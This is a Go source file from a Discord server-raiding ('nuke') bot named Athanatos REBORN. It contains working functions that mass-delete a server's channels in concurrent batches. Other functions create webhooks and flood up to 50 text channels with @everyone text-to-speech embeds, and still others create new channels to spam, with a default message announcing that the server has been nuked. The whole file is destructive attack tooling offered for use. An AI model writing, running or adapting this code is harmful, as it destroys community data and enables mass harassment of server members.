package creating

import (
	"Athanatos/core/requests"
	"Athanatos/core/utils"
	"encoding/json"
	"fmt"
	"os"
	"sync"
	"time"

	"github.com/bwmarrin/discordgo"
	"github.com/joho/godotenv"
)

func DeleteChannels(s *discordgo.Session, channels []*discordgo.Channel) {
	const batchSize = 50

	for i := 0; i < len(channels); i += batchSize {
		end := i + batchSize
		if end > len(channels) {
			end = len(channels)
		}
		batch := channels[i:end]

		var wg sync.WaitGroup
		wg.Add(len(batch))

		for _, channel := range batch {
			go func(ch *discordgo.Channel) {
				defer wg.Done()
				s.ChannelDelete(ch.ID)
			}(channel)
		}

		wg.Wait()
		time.Sleep(time.Second)
	}
}

func FloodExistingChannels(s *discordgo.Session, m *discordgo.MessageCreate, channels []*discordgo.Channel, username string, avatarurl string) {
	godotenv.Load()

	EMBED_DESCRIPTION := utils.TruncString(os.Getenv("EMBED_DESCRIPTION"), 4096)
	EMBED_TITLE := utils.TruncString(os.Getenv("EMBED_TITLE"), 256)
	EMBED_IMG_URL := os.Getenv("EMBED_IMG_URL")

	if EMBED_DESCRIPTION == "" {
		EMBED_DESCRIPTION = "```This server was unfortunately nuked by Athanatos REBORN, a modified version of the [original Athanatos bot](https://github.com/n7tr/Athanatos-Discord-Bot) made by Blood Group.\nYou can find the modified source code [here](https://github.com/at48/athanatos-reborn).```"
	}
	if EMBED_TITLE == "" {
		EMBED_TITLE = "**This server has been nuked by Athanatos REBORN**"
	}
	if EMBED_IMG_URL == "" {
		EMBED_IMG_URL = "https://github.com/at48/athanatos-REBORN/blob/main/src/athanatos-REBORN.png?raw=true"
	}

	guild, err := s.State.Guild(m.GuildID)
	if err != nil {
		fmt.Println("Error getting guild: ", err)
		return
	}

	embed := discordgo.MessageEmbed{
		Title:       EMBED_TITLE,
		Description: EMBED_DESCRIPTION + "\n\n" + "> **Bot joined at: ** " + "`" + fmt.Sprint(guild.JoinedAt) + "`\n\n",
		Color:       16777215,
		Thumbnail:   &discordgo.MessageEmbedThumbnail{URL: EMBED_IMG_URL},
	}

	messagePayload := discordgo.MessageSend{
		Content: "@everyone",
		Embeds:  []*discordgo.MessageEmbed{&embed},
		TTS:     true,
	}
	webhookPayload := discordgo.WebhookParams{
		Username:  username,
		AvatarURL: avatarurl,
		Content:   "@everyone",
		Embeds:    []*discordgo.MessageEmbed{&embed},
		TTS:       true,
	}

	messageData, _ := json.Marshal(messagePayload)
	webhookData, _ := json.Marshal(webhookPayload)

	var wg sync.WaitGroup
	textChannels := 0
	for _, channel := range channels {
		if channel.Type != discordgo.ChannelTypeGuildText {
			continue
		}
		if textChannels >= 50 {
			break
		}
		textChannels++

		wg.Add(1)
		go func(ch *discordgo.Channel) {
			defer wg.Done()

			hookData, _ := json.Marshal(map[string]string{"name": "hook"})
			createdHook := requests.Sendhttp("https://discord.com/api/v9/channels/"+ch.ID+"/webhooks", "POST", hookData)

			type webhookResponse struct {
				URL string `json:"url"`
			}
			var webhook webhookResponse
			if err := json.Unmarshal([]byte(createdHook), &webhook); err != nil || webhook.URL == "" {
				webhook.URL = ""
			}

			for i := 0; i < 7; i++ {
				if webhook.URL != "" {
					requests.Sendhttp(webhook.URL, "POST", webhookData)
					requests.Sendhttp(webhook.URL, "POST", webhookData)
				}
				requests.Sendhttp("https://discord.com/api/v9/channels/"+ch.ID+"/messages", "POST", messageData)
				time.Sleep(time.Second)
			}
		}(channel)
	}
	wg.Wait()
}

func TextSpam(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup, username string, avatarurl string) {
	godotenv.Load()

	CHANNEL_NAME := os.Getenv("CHANNEL_NAME")
	EMBED_DESCRIPTION := os.Getenv("EMBED_DESCRIPTION")
	EMBED_TITLE := os.Getenv("EMBED_TITLE")
	EMBED_IMG_URL := os.Getenv("EMBED_IMG_URL")

	CHANNEL_NAME = utils.TruncString(CHANNEL_NAME, 100)
	EMBED_DESCRIPTION = utils.TruncString(EMBED_DESCRIPTION, 4096)
	EMBED_TITLE = utils.TruncString(EMBED_TITLE, 256)

	if EMBED_DESCRIPTION == "" {
		EMBED_DESCRIPTION = "```This server was unfortunately nuked by Athanatos REBORN, a modified version of the [original Athanatos bot](https://github.com/n7tr/Athanatos-Discord-Bot) made by Blood Group.\nYou can find the modified source code [here](https://github.com/at48/athanatos-reborn).```"
	}
	if EMBED_TITLE == "" {
		EMBED_TITLE = "**This server has been nuked by Athanatos REBORN**"
	}
	if EMBED_IMG_URL == "" {
		EMBED_IMG_URL = "https://github.com/at48/athanatos-REBORN/blob/main/src/athanatos-REBORN.png?raw=true"
	}
	if CHANNEL_NAME == "" {
		CHANNEL_NAME = "> Athanatos REBORN <"
	}

	guild, err := s.State.Guild(m.GuildID)
	if err != nil {
		fmt.Println("Error getting guild: ", err)
		return
	}

	thumbnail := discordgo.MessageEmbedThumbnail{
		URL: EMBED_IMG_URL,
	}

	embed := discordgo.MessageEmbed{
		Title:       EMBED_TITLE,
		Description: EMBED_DESCRIPTION + "\n\n" + "> **Bot joined at: ** " + "`" + fmt.Sprint(guild.JoinedAt) + "`\n\n",
		Color:       16777215,
		Thumbnail:   &thumbnail,
	}

	dataMsg := discordgo.MessageSend{
		Content: "@everyone",
		Embeds:  []*discordgo.MessageEmbed{&embed},
		TTS:     true,
	}

	dataHookMsg := discordgo.WebhookParams{
		Username:  username,
		AvatarURL: avatarurl,
		Content:   "@everyone",
		Embeds:    []*discordgo.MessageEmbed{&embed},
		TTS:       true,
	}

	dataMap := map[string]string{"name": string(CHANNEL_NAME), "type": "0"}
	jsonData, _ := json.Marshal(dataMap)

	data := requests.Sendhttp("https://discord.com/api/v9/guilds/"+m.GuildID+"/channels", "POST", jsonData)

	time.Sleep(time.Second)

	type ResponseData struct {
		ID string `json:"id"`
	}

	var responseData ResponseData
	err = json.Unmarshal([]byte(data), &responseData)
	if err != nil {
		fmt.Println("There's an error while decoding JSON:", err)
		return
	}
	dataHook := map[string]any{
		"name": "hook",
	}

	hookData, _ := json.Marshal(dataHook)
	createdHook := requests.Sendhttp("https://discord.com/api/v9/channels/"+responseData.ID+"/webhooks", "POST", hookData)

	time.Sleep(time.Second)

	type ResponseDataHook struct {
		URL string `json:"url"`
	}

	var responseDataHook ResponseDataHook

	err2 := json.Unmarshal([]byte(createdHook), &responseDataHook)
	if err2 != nil {
		fmt.Println("There's an error while decoding JSON:", err2)
		return
	}

	jsonData, _ = json.Marshal(dataMsg)
	hookData, _ = json.Marshal(dataHookMsg)

	for i := 0; i < 7; i++ {
		//wg.Add(1)
		go func() {
			//defer wg.Done()
			requests.Sendhttp(responseDataHook.URL, "POST", hookData)
			requests.Sendhttp(responseDataHook.URL, "POST", hookData)

			requests.Sendhttp("https://discord.com/api/v9/channels/"+responseData.ID+"/messages", "POST", jsonData)
		}()
		time.Sleep(time.Second)

	}
}
